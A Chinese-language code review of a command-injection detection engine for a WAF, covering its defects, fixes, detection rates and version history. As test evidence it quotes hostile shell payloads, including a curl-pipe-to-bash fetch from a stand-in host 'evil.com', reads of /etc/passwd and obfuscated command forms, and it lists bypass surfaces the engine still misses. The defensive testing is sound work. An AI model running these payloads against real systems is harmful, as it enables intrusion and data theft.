# 审查报告：`cmdi_v2_shell.md`（V2 命令注入检测引擎）

> **范围说明（V4.0.0，2027-01-01）**：本仓库按“只做引擎 + 规则即代码”收敛：已移除 HTTP 适配层（`waf/`）、检测服务（`service/`）与 HTTP 基准（`benchmark/`）；规则不再以 YAML/二进制规则包分发，437 条规则表与评分配置改为 C 表项直接编译进引擎（`src/cmdi_rules_data.c`）。以下涉及这些组件或旧规则包的内容为历史记录，当前仓库仅保留引擎库、CLI、`demo/`、自测用例与自建语料评测。

审查对象：原始设计文档 `cmdi_v2_shell.md`（架构说明 + `cmdi_v2.c` 完整代码，432 条规则声明 / 7 条 demo 规则）。
审查方法：逐行静态审查 → 原文代码原样抽取为 `baseline/doc_original.inc` 编译运行 → 自建标注语料（292 条）对照评测 → 修复版 ASan/UBSan + 30 万次随机 fuzz。
审查日期：2026-12-26。编译器：Apple clang 21.0.0（`-O2 -std=c11 -Wall -Wextra`）。

---

## 0. 结论摘要

| 审查维度 | 结论 |
| :--- | :--- |
| **是否有方案** | **有，架构成立**：流式迷你 Shell 解析 + 2-bit 权重表 + 16×16 类别邻接矩阵 + 作用域隔离的局部误报抑制，四层职责清晰，常量时间查表成立。 |
| **方案文档是否完整到可直接实现/上线** | **不够**。缺 4 项必需内容：① 432 条规则数据本身（原文仅 7 条 demo）；② 误报率/检出率评测（原文仅 7 条演示用例，无负样本）；③ 阈值与处置动作（告警/拦截分界）；④ 输入前置契约（URL/表单解码、字符集、大小写、截断语义）与容量上限。 |
| **代码缺陷** | 共确认 **18 项**（P0 × 2、P1 × 6、P2 × 10），其中 **P0-1 为远程 DoS 死循环**、**P0-2 为可绕过截断**，均在原文代码上实测复现。 |
| **误报率 / 检出率（原文 demo）** | 同一 292 条语料、阈值 60 下：**TPR 40.6%（69/170），FPR 3.3%（4/122）**，并出现 **1 例解析器死循环**；文档自带的 7 条用例中第 6 条本身只得到 45 分（LOW，漏报）。 |
| **修复后（V2.1）** | **TPR 97.7%（166/170），FPR 0.8%（1/122）**，292 条语料 + 30 万 fuzz 无崩溃/无 UB；432 条规则独立规则包 `rules/cmdi_rules.blob` 实测 **19,056 B（18.61 KiB）**，平均 **280 ns/eval**。 |
| **落地形态** | 权责分离：公共 API（`include/cmdi.h`）/ 检测引擎（`cmdi_engine.c`，无 IO、不感知规则来源）/ 规则集（`cmdi_ruleset.c`，加载校验查表）/ 独立规则文件（`rules/rules.yaml` → `rules/cmdi_rules.blob`）/ 独立 CLI（`cmdi_cli.c`）；规则包带魔数、版本、布局与 CRC32 校验，损坏即拒绝加载 |
| **总体判定** | 原实现**不能直接照抄上线**；架构保留、缺陷修复后可以落地 —— 已按修复版实现并评测（见 `README.md`、`results/report.md`）。 |

---

## 1. 方案声明逐条核对

| 原文声明（章节） | 核对结果 | 证据 |
| :--- | :--- | :--- |
| 零 `malloc` 热路径（一） | 成立 | `evaluate_v2` 全部栈变量；修复版同样只在 `ruleset_build` 分配一次 |
| 迷你 Shell 解析：引号/转义/续行/ANSI-C/`${IFS}`/`$()`/反引号/子壳/重定向/变量展开（一、四 §5） | **部分不成立** | 双引号内 `$()`/反引号不解析（D3）；重定向目标被丢弃（D4）；`${IFS}` 处理成立 |
| 2-bit 打包权重表，单条移位取值（一） | 成立 | `(arg_2bit >> (atype*2)) & 3`，按单元取最大档位而非累加（三§1 成立） |
| 透传命令保链（三§2） | 成立 | `; id; echo ok; curl http://evil.com` → 165，`echo` 未覆盖 `prev_cat=QUERY` |
| 局部抑制：出现 `; \| && \|\| $()` 或混淆标记即失效（三§3） | **与实现不一致** | 实现只对 `global_obfusc`/局部 `escaped` 判断，分隔符不置位，首 Token 仍被抑制（D8） |
| 432 规则内存约 19.2 KB（二） | **不符**（数值碰巧接近，但结构推导错误） | 原文 `sizeof(CmdSlotV2)=24` → 1024 槽 = 24,576 B，实际约 27.5 KB；`BlobHeaderV2` 为 284 B（含 256 B 矩阵，表中又单列矩阵且写 48 B，重复计算）（D9） |
| 单次检测 < 0.5 μs（二） | 成立（量级） | 原文 7 规则 demo 97.8 ns/eval；修复版 432 规则 19 KB 独立规则包为 280 ns/eval（本机 `-O2`，混合长度语料） |
| 7 条对抗用例均能检出（四 §7） | **不成立** | 第 6 条 `127.0.0.1; </etc/passwd c'a't` 实测 45 分 LOW（基准应告警）；第 5 条 125 成立 |
| 防绕过：前缀填充/超长 Token | **不成立** | `"a "*200 + "; cat /etc/passwd"` 基线 0 分（128 token 截断）；5000 字节单 Token 直接死循环（D1/D2） |

---

## 2. 缺陷清单

级别定义：**P0** 可直接导致 WAF 不可用或稳定绕过；**P1** 典型绕过/语义错误；**P2** 正确性、鲁棒性、可维护性与文档问题。

### P0

| ID | 位置（原文 §5/§6） | 缺陷 | 复现证据 | 修复（V2.1） |
| :--- | :--- | :--- | :--- | :--- |
| **D1** | `parse_shell_stream` 词内折叠分支 | **死循环 DoS**：`if (arena_used < MAX_ARENA_SIZE-1) arena[arena_used++] = in[i++];` —— arena 写满后 `i` 不再前进。任意 >4095 字节且无空白的 Token（长 base64、长 ASCII 参数）即无限循环，单请求打满一个 worker | 基线在 `"A"*5000 + "; cat /etc/passwd"` 上 1 s 超时被强杀（`results/report.md` §1） | 改为事件流式 tokenizer + 单 Token 固定 512 B 缓冲；超长仅截断该词（命令名上限 64 B，不影响识别），扫描继续 |
| **D2** | `parse_shell_stream` 外层循环条件 `tok_cnt < MAX_TOKENS` | **静默截断绕过**：超过 128 Token 或 arena 4096 B 后剩余输入直接丢弃，无 `truncated` 标志、无降级策略；前缀填充即可把 payload 挤出检测窗口 | `"a "*200 + "; cat /etc/passwd"` 基线 **0 分**；`"hello world "*40 + "; id"` 基线 0 分 | 流式解析无总长度/Token 数上限，O(1) 内存；`padded` 组 4 条修复版全部命中 |

### P1

| ID | 位置 | 缺陷 | 复现证据 | 修复 |
| :--- | :--- | :--- | :--- | :--- |
| **D3** | 解析器引号分支 / `evaluate_v2` | **引号内命令替换不解析**；**脚本串不展开**：双引号内 `$( )`/反引号被当字面量折叠；`sh -c '...'`、`bash -c`、`cmd /c`、`powershell -Command`、`python -c`、`eval` 的字符串参数不二次解析；仅识别 `-c/-e/-d/-i` 开关本身没有后续动作 | `echo "$(cat /etc/passwd)"` 基线 **2 分**；`; bash -c 'curl http://evil.com/x.sh \| bash'` 基线 **0 分**；`; cmd /c whoami` 0 分；`; python3 -c "...os.system('id')"` 0 分 | 引号/子壳/反引号用显式帧栈（上限 16）；解释器 `-c/-e/-r/-Command/...` 后的非选项参数作为脚本串递归解析（深度 4）；`eval/iex/awk` 首参自动视为脚本；PowerShell `-enc/-EncodedCommand` 直接 150 分 |
| **D4** | `evaluate_v2` 的 `TOK_REDIR` 分支 | **重定向目标被丢弃**：`if (i+1 < tok_cnt && tokens[i+1].type == TOK_WORD) i++;` 直接跳过目标词，`</etc/passwd` 的敏感路径信号完全丢失；裸重定向（`> /etc/passwd`）无任何分数 | 文档自带用例 `127.0.0.1; </etc/passwd c'a't` = **45 LOW**；`; cat </etc/passwd` = 45；`; > /etc/passwd` = 0 | 重定向目标按参数分类并施加 tier floor（`ARG_PATH_SYS→3`、URL/VAR→2），计入当前命令或挂起给下一个命令；只有重定向无命令时按 `25 + weight_lut[tier]` 计分（reason `REDIRECT_SENSITIVE_PATH`） |
| **D5** | `evaluate_v2` 参数分支 | **包装器不解包**：`env/sudo/xargs/timeout/nohup/watch/nice/command/flock/strace/wmic/...` 参数位置的命令不再识别，`sudo cat /etc/passwd` 仅 35 分甚至 0 分；`find ... -exec cat` 只靠 `-exec` 开关碰运气 | `; sudo cat /etc/passwd`、`; env cat /etc/passwd`、`; xargs -I{} cat /etc/passwd`、`; wmic process call create cmd.exe` 基线 **0 分** | `CAT_EXEC_DIRECT` 参数位置做命令归一化+查表，命中则结算前单元并按完整基础分开新单元（`wrapper` 组 12/12 命中） |
| **D6** | `lookup_cmd_v2` / 解析器 | **命令名不归一化**：无 ASCII 小写（Windows/PowerShell 大小写不敏感）；`.exe/.bat/.cmd/.com` 后缀未剥离；盘符路径 `C:\Windows\System32\cmd.exe` 的反斜杠在 POSIX 转义规则下被吞掉，变成 `C:WindowsSystem32cmd.exe`；`%COMSPEC%` 无规则 | `C:\Windows\System32\cmd.exe /c whoami` 基线 **0 分**；`cmd.exe /c type C:\Windows\win.ini` 0 分；`; type C:\Windows\System32\drivers\etc\hosts` 45 分 | `normalize_cmd`：ASCII 小写、仅对路径形态（`/`、`./`、`../`、`~`、含 `\`、盘符）取 basename、剥后缀；盘符路径开头的 `\` 按分隔符保留；新增 `%comspec%` 规则；`mkfs.*` 别名到 `mkfs` |
| **D7** | `classify_arg` | **越界读 / 条件错误**：`if (len >= 4 && (memcmp(w,"http://",7)==0 \|\| memcmp(w,"https://",8)==0))`——长度门槛 4 却比较 7/8 字节；`/etc/`、`/bin/`（5 字节）、`/proc/`（6 字节）配 `len>=4`；`/dev/tcp/` 9 字节也配 `len>=4`。词位于 arena 末尾时会读出缓冲边界，属 UB；同时 `w[0]=='/'` 且 `len==4` 的 `/et` 类判断依赖后续内存 | 代码审查 + 原始 `arena` 为 4096 定长、词后仅补 1 字节 `\0` | 每个前缀按真实长度比较（`len>=7/8/6/5…`）；补齐 `https`、`ftp`、IPv4、Windows 敏感目录/去斜杠形态、`.ssh/`、`/root/`、块设备等模式 |
| **D8** | `is_locally_suppressed` / `evaluate_v2` | **局部抑制三处偏差**：① 文档称出现 `; \| && \|\| $()` 抑制即整体失效，实现中分隔符不置 `global_obfusc`，首个 Token 仍被抑制（`escaped` 是局部且初值 false）；② `c >= 0x80` 计为二进制字节，正常 UTF-8 中文文本（每字节 ≥0x80）比例必然 ≥25%，会被当二进制抑制；③ JWT 判据仅“以 `eyJ` 开头 + 含 `.`”，过宽 | 阅读 §3 与 §6 对照；`is_locally_suppressed` 的实现；UTF-8 任一 16 字节以上中文词均触发 ② | 进入评估前对原始输入做一次 `has_escapement` 预扫描（`; \| & $ \` ( ) < >` 任一），命中则本轮完全关闭抑制（与文档语义一致）；二进制仅统计 ASCII 控制字符（`<0x20` 除 `\t\n\r`、`0x7f`）；JWT 收紧为 `eyJ` 前缀 + ≥2 个 `.` + 仅 base64url 字符 + 长度 ≥32 |

### P2

| ID | 位置 | 缺陷 | 修复 |
| :--- | :--- | :--- | :--- |
| **D9** | §2 内存表 / `CmdSlotV2` | 结构体实际 24 B（`hash`8+`str_off`4+`str_len`2+`base`1+`cat`1+`arg_2bit`4=20→padding 24），1024 槽 24,576 B；总内存约 27.5 KB 而非 19.2 KB；`BlobHeaderV2` 284 B（含 256 B 矩阵），表中“48 B”又把矩阵单列 256 B，重复计算 | 槽位重排为 16 B：`hash32 + str_off32 + arg_2bit32 + str_len16 + base8 + cat8`（`_Static_assert(sizeof==16)`）；32-bit FNV + 全串比对（碰撞只多一次探测）；实测 blob 19,056 B = 头部 308 + 对齐 4 + 槽表 16,384 + 字符串池 2,354 + 尾部对齐 6，独立成 `rules/cmdi_rules.blob` |
| **D10** | `evaluate_v2` 入口 | 直接从 `rs->blob` 强转 `BlobHeaderV2`，不校验 `magic`/`total_size`/`hash_mask` 是否 2^n-1/偏移是否越界；损坏或版本不匹配的 blob 可越界读 | 入口校验魔数、尺寸、槽表与字符串池边界，非法返回 `INVALID_RULESET`/100 |
| **D11** | `lookup_cmd_v2` | 路径剥离过宽：对任意含 `/` 的词取最后一段。URL 尾部 `/id`、`a/id`、`x/cat` 都会被当成命令（`https://example.com/a&b=https://example.com/id` 中 `id` 得完整 60 分） | 仅路径形态剥离（见 D6）；URL/普通文本不入此分支 |
| **D12** | 词法/求值 | `{ }` 保留字占命令位：`; { cat /etc/passwd; }` 把 `{` 当命令，`cat` 落入参数位而丢失；花括号展开 `{cat,/etc/passwd}` 无处理 | 单字符 `{`/`}` 不占命令位；`{cmd,arg,...}` 首元素按命令查表、其余按参数定级，并置 `OBF_BRACE_EXPAND` |
| **D13** | `evaluate_v2` 未知混淆命令 | `escaped && (QUOTE_SPLIT\|ESCAPE\|ANSI_C)` 一律 +110；Windows 路径分隔符被折叠成 `ESCAPE` 后，`; D:\data` 触发 110 误报（基线 4 条误报之一） | 收紧为：`QUOTE_SPLIT`/`ANSI_C` 直接触发；`ESCAPE` 需“纯字母、≤16 字符、不含 `:` `/` `.`”（如 `\c\a\t`、`r\m`） |
| **D14** | `OBF_GLOB_PATH` 与枚举注释 | 注释写 `* ? [a-z]`，实现只判 `w[0]=='/' && 含 '?'`；`classify_arg` 的 `ARG_GLOB` 同样只看 `? *` | 参数分类补 `[`；obf 位保持文档原判据并注释说明其仅作混淆标记，不单独决定风险 |
| **D15** | 子壳深度 | `MAX_SUBSHELL_DEP=8` 超限直接 150 CRITICAL；合法深层括号文本（Excel 公式、Lisp、JS 嵌套）9 层即被当 CRITICAL，且与“误报抑制”目标冲突 | 帧栈上限提到 16（栈仍静态有界）；嵌套脚本递归上限 4（超限 130） |
| **D16** | 评分与阈值 | 文档未定义告警阈值；非转义上下文 `base/4` 折扣未说明，导致 `; id`=55（低于 MEDIUM 60 无法告警）、裸 `cat /etc/passwd`=91、裸 `id`=15；`RuleSetV2.refcount`、`str_size` 声明未使用，无 build/free/校验 API | 明确分级 `MEDIUM≥60 / HIGH≥100 / CRITICAL≥150（含混淆加权与 ≥150）`；将 `id/uname/ps/printenv/kill/crontab/net/reg/schtasks/ssh…` 基础分校准到 ≥60；保留 `STANDALONE_DIV=4` 并文档化；提供 `cmdi_ruleset_build/free`、`cmdi_eval`、`cmdi_level_name`，校验字段 |
| **D17** | 工程化 | 无单测、无 fuzz、无内存安全验证；手写状态机边界多（引号未闭合、`$@`、`^`、`${}` 嵌套等） | `--fuzz N` 随机测试；`-fsanitize=address,undefined` 跑全语料 + 30 万随机输入通过 |
| **D18** | 文档 §一/§三/§四 | 432 条规则未随文（仅 7 条 demo，`432/1024=0.42` 的容量表与延迟数据实际无法复现）；无 FPR/TPR 评测；无 URL/表单解码、字符集、Content-Type 等前置契约；无 Windows 大小写/别名说明 | 规则数据外置：`rules/rules.yaml`（432 条，11 大类）+ `tools/rulec.py` 编译为独立二进制规则包 `rules/cmdi_rules.blob`（运行期加载并校验，格式与校验规则见 `rules/README.md`）；`tools/make_corpus.py` + `tools/eval.py` 生成可复现指标（`results/report.md`）；前置契约写入 `README.md` |

---

## 3. 误报率 / 检出率：原文 vs 修复版

语料 292 条：恶意 170（23 个技术族），正常 122（15 类，含自然语言、URL、路径、JSON、JWT/Base64、中文、SQL/HTML/代码、UA/Cookie、命令示例文本、长文本）。
判定口径：`score ≥ 60`（MEDIUM 及以上）视为告警。完整逐阈值表格、分族召回、逐条漏报/误报见 `results/report.md`。

| 指标（阈值 60） | 原文 demo | 修复版 V2.1 | 修复版 V3（Stage A） |
| :--- | :--- | :--- | :--- |
| TPR（检出率） | 69/170 = 40.6% | 166/170 = 97.7% | **167/170 = 98.2%** |
| FPR（误报率） | 4/122 = 3.3% | 1/122 = 0.8% | **0/122 = 0.0%** |
| 解析器死循环 | 1 例 | 0 | 0 |
| 阈值 100 时 TPR / FPR | 25.9% / 2.5% | 60.0% / 0.8% | 60.0% / 0.0% |
| 困难正常 90 条误报 | — | — | **0/90 = 0.0%** |
| 语法/方言对抗（35 条） | — | — | **35/35 = 100%** |
| 平均延迟（ns/eval） | — | ~281 | **~270** |

- 原文 TPR 低的首要原因是规则集只有 7 条（`ls/ps/uname/sudo/ssh/rm/mkfs/...` 全部不在表中），其次才是 D3–D6 的解析缺陷；即便只看“命令在规则内”的族，原文的 `cmd_sub` 69%、`redirect` 14%、`nested_script` 29%、`padded` 25% 也明确暴露实现缺陷。
- 原文 4 条误报：``The `cat` command…``、`INSERT INTO logs (msg) VALUES ('user login ok');`、`print("hello, world!")`、`C:\temp\new; D:\data` —— 全部由 `ESCAPED_OBFUSCATED_UNKNOWN_CMD`（D13）或子壳深度规则造成；修复版仅保留 1 条固有歧义误报（`sudo cat /etc/hosts`，值本身即一条完整 shell 命令）。
- V2.1 的 4 条残余漏报全部在 `standalone` 组（值为裸 `whoami`/`id`/`curl <url>`/`wget <url>`，无分隔符、无高危参数位），是 `STANDALONE_DIV=4` 压误报的既定折衷。V3 通过“URL 可执行扩展名（`.sh/.exe/.ps1/...`）参数档位下限”补回 `curl http://evil.com/shell.sh`；随后 V3.1 将 `/etc` 下元数据路径（hosts/hostname/resolv.conf/os-release 等）移出敏感路径档位，`sudo cat /etc/hosts` 由 125 降至 45（LOW），**自建集 FPR 降至 0/122（0.0%）**；剩余 3 条漏报（裸 `whoami`/`id`/`wget <url>`，58 分距阈值 2 分）为既定折衷。 V3.5.1 起裸 `whoami`/`id` 经“整段输入即单条裸侦察命令不折扣”补至 60/85 命中（自建集 170/170），仅余裸 `wget/curl <url>` 58 分。

### 评测的性质与局限（必须如实说明）

1. 语料为**自建、单标注**（170 正 / 122 负），不是独立第三方基准；能证明“相对原文的修复有效、相对缺陷的敏感度”，**不能替代**上线前用真实业务流量负样本做的阈值/权重再校准。
2. 负样本里有 16 条“命令示例文本”（`sudo systemctl restart nginx`、`python -c "print('hello')"` 等）与 1 条完整 shell 行；修复版对完整 shell 行必然告警，这是 payload 级检测器的固有歧义，需 WAF 层按参数名/业务场景放行。
3. 延迟为本机单线程 `-O2` 微基准（Apple clang 21 / macOS），不同 CPU、不同平均长度会变化；19 KB 常驻 blob 的 L1d 结论在 32 KB L1d 上成立。
4. 基线单条超时 1 s 被计为未命中（同时单列为死循环缺陷），并非其真实检出能力。

---

## 4. 修复版相对原文的设计变更清单

职责边界：公共 API `include/cmdi.h`；引擎 `src/cmdi_engine.c`（不感知规则来源、无 IO、热路径零分配）；规则集 `src/cmdi_ruleset.c`（加载校验/查表）；规则源与规则包 `rules/rules.yaml` → `rules/cmdi_rules.blob`（`tools/rulec.py` 编译，运行期加载）；CLI `src/cmdi_cli.c`（独立可执行）。上一版“单文件 + 编译期嵌入规则数组”的临时形态已废弃。

| 变更 | 原因 |
| :--- | :--- |
| 解析器由“先存 Token 数组再求值”改为**流式回调求值**（`scan_stream → eval_word/ev_boundary/…`） | 消除 D1 死循环与 D2 截断；热路径内存 O(1)（单 Token 512 B 缓冲） |
| 新增显式帧栈处理 `"…"`、`$( )`、`( )`、反引号、`$(( ))`，单引号/ANSI-C 内联字面折叠 | 修复 D3；对合法嵌套公式（≤16 层）不误杀（D15） |
| 求值器增加：重定向目标定级、包装器解包、脚本串递归、`{ }` 关键字/花括号展开、`mkfs.*` 别名 | 修复 D4/D5/D12；`nested_script`/`wrapper`/`redirect` 召回从 14%–29% 提到 100% |
| 规则表 432 条落地（11 类、16 种参数类型 2-bit 权重），生成器校验唯一性/总数 | 修复 D18；原文的 0.42 负载因子与内存表变为真实可验证 |
| 槽位 16 B 定长、32-bit 哈希 + 全串比对 | 使 §2 的 16,384 B 槽表成立（D9），实测 blob 19,056 B |
| **按权责拆分**：`libcmdi.a`（引擎 + 规则集）+ `rules/cmdi_rules.blob`（规则数据，运行期加载）+ `cmdi_cli`（工具） | 上一版单文件混装引擎/规则/CLI 无法独立升级规则与审计边界；现规则（含 LUT 与邻接矩阵）与引擎完全解耦，规则包经魔数/版本/布局/CRC32/槽内容五层校验后才参与检测（`rules/README.md` §4） |
| 抑制开关按文档语义改为**输入级预扫描**关闭 | 对齐 §三§3 声明（D8） |
| 评分口径显式化：MEDIUM 60 / HIGH 100 / CRITICAL 150；`id` 等校准至 60；脚本语言解释器 `-c/-e` 开关档位降为 1 | 消除 `; id` 无法告警（D16），同时避免 `python -c "print(1)"` 类示例文本误报 |

---

## 5. 仍未覆盖的绕过面（残余风险，非缺陷）

| 残余面 | 说明 |
| :--- | :--- |
| 编码层 | 引擎不做 URL/HTML 实体/Unicode 归一化；`%3bcat%20/etc/passwd`、双重编码、全角字符需上层先解码一次（且只解一次，避免二次解码绕过） |
| 八进制/`printf` 构造 | **V3 已覆盖** `$'\143\141\164'`（ANSI-C `\xHH`/`\NNN` 八进制解码）；`printf '\143…' \| sh` 运行期构造仍不解码（依赖管道 `\| sh` 触发） |
| 变量拼命令名 | **V3 已覆盖** `c${x}at` / `c%x%at`（归一化去变量后查表，`CMDI_SYN_VAR_SPLICE`）；`${PATH:0:1}` 子串切片拼接仍未还原 |
| 编码载荷内容 | **V3 已覆盖** PowerShell `-enc`/`-EncodedCommand`：base64（含 URL-safe）→ UTF-16LE 自动转 ASCII → 递归检测（深度上限 2，`CMDI_SYN_BASE64`）；任意 base64 非 `-enc` 命令内容仍仅由解码命令链评分 |
| Windows 特殊展开 | **V3 已覆盖** `%var:~i,j%`、`!var!` 延迟展开、`%COMSPEC%` 变量命令、`for /f` 的 `('cmd')` 子命令、`^` 转义；`call` 二次展开仍未建模 |
| 裸弱命令 | **V3.5.1 已修复** `whoami`/`id`/`uname`/`printenv`（整段输入即单条裸侦察命令且基础分≥60 时不折扣）；裸 `wget/curl <url>` 仍为 58 分（需 WAF 参数名/上下文策略补足），`curl <url>` 带可执行扩展名已补至命中 |
| 上下文 | 引擎不看参数名、Content-Type、请求方法、同名参数多次出现；业务白名单/例外应由 WAF 层完成 |
| 单 Token 长度 | 解码后单 Token 超过 511 B 只保留前缀参与命令查表（不影响其余输入扫描） |

### 接入前置契约（必须由 WAF 层保证）

1. **归一化一次**：按 Content-Type 做 URL/表单解码（`+`→空格、`%XX`）→ 统一转 UTF-8 → 不做二次解码；引擎按原始字节切片，NUL 安全（`len` 显式传入，不依赖 `\0` 结尾）。
2. **判定动作**：`score ≥ 60` 告警/记录，`≥ 100` 可拦截，`CRITICAL` 拦截；`LOW（1–59）` 只做日志特征，不参与拦截，避免 `; cat` 这类文本误伤。
3. **规则集生命周期**：`cmdi_ruleset_build()` 在进程启动时调用一次，blob 构建后只读，可跨线程共享；`cmdi_ruleset_free()` 仅在退出/热更新时调用（引用计数留给宿主管理）。
4. **容量**：无输入长度上限（流式），但建议在 WAF 层对单参数 >8 KB 走采样/截断策略并单独标记，避免 CPU 放大。

---

## 6. V3（Stage A 文法解析）落地后的说明

V3 按 `ROADMAP.md` §3 完成：解析器独立为 `src/cmdi_parser.c`（手写词法状态机 + 递归下降 `script → list → pipeline → simple`，含子壳/命令替换/重定向/heredoc/保留字/引号/ANSI-C/cmd/PowerShell 方言），引擎 `src/cmdi_engine.c` 重写为回调驱动，规则包升 `format_version=3`（新增 `feat_flags`/`syntax_params` 字段，旧 v2 包按 `VERSION` 拒绝），`cmdi_result_t` 末尾新增只读诊断字段 `syntax`（`CMDI_SYN_*`，公共 API 增量兼容）。

- 指标变化：292 语料 TPR 97.7% → **98.2%（167/170）**，FPR 0.8% → **0.0%（0/122）**；新增 `corpus/syntax_adv.tsv` 35 条语法/方言对抗 **35/35=100%**、`corpus/benign_hard.tsv` 90 条困难正常样本 **0/90 误报**（修复前 4/90：JS 调用/switch 标签、SQL 括号与 printf 代码）；延迟 **约 270 ns/eval**。
- V3.1 误报修复：① 简单命令内部的 `(` 不再当作子壳（仅 list 层命令位/分隔符后生效，函数定义 `name()` 保留；cmd `for /f in ('cmd')` 单独按方言处理）；② 引号词以 `:` 结尾（代码标签/映射键）不再触发未知混淆命令 110；③ `/etc` 元数据文件不计敏感路径档位（凭据/持久化文件仍计 80 分档）。
- 修复的残余面：§5 中“八进制 ANSI-C / 变量拼命令名 / `-enc` 载荷内容 / Windows `%var:~i,j%`·`!var!`·`for /f` / 复合语句保留字被当参数漏检”均已覆盖（对照 `CMDI_FEAT_*` 与 `CMDI_SYN_*`）。
- 仍保留：§5 表中未加粗的项（上层编码归一化、`${PATH:0:1}` 子串、`printf` 运行期构造、`call` 二次展开、裸弱命令、参数名/上下文策略、单 Token 511 B 前缀查表）。

## 附：V4.0.0 规则即代码（2027-01-01）

- **动机**：规则规模稳定（437 条）、部署形态单一，YAML → 二进制 blob → 运行期加载/校验/CRC 链路带来额外构建步骤、文件分发与失败面（fail-closed 加载、热更新句柄生命周期）而无对应收益；改用“规则即代码”。
- **实现**：`src/cmdi_rules_data.c` 以 C 表项定义 437 条命令规则（`name/base/category/weight[ARG_*]`）与评分配置 `cmdi_cfg`（`feat_flags/weight_lut/adj_matrix/obf_unknown_cmd/redirect_base/encoded_score/decode_max_depth`）；`src/cmdi_rules.c` 提供按名称二分查表与 `cmdi_info()`；删除 `src/cmdi_ruleset.c`、`rules/rules.yaml`、`rules/cmdi_rules.blob`、`tools/rulec.py`。
- **API 收敛**：`cmdi_eval(input, len, out)`、`cmdi_info()`、`cmdi_level_name()`、`cmdi_version()`、`cmdi_api_version()` 共 5 个导出符号；移除规则集句柄、加载/释放与状态码接口（API 版本 5，版本 4.0.0）。
- **兼容性**：检测语义与规则内容逐条等价（由原 YAML 导出生成）；自测 61 条、`make eval` 指标与 V3.6.0 一致（TPR 170/170、FPR 0/122、adv 35/35、hard 0/90），延迟 ~0.47 µs/eval。
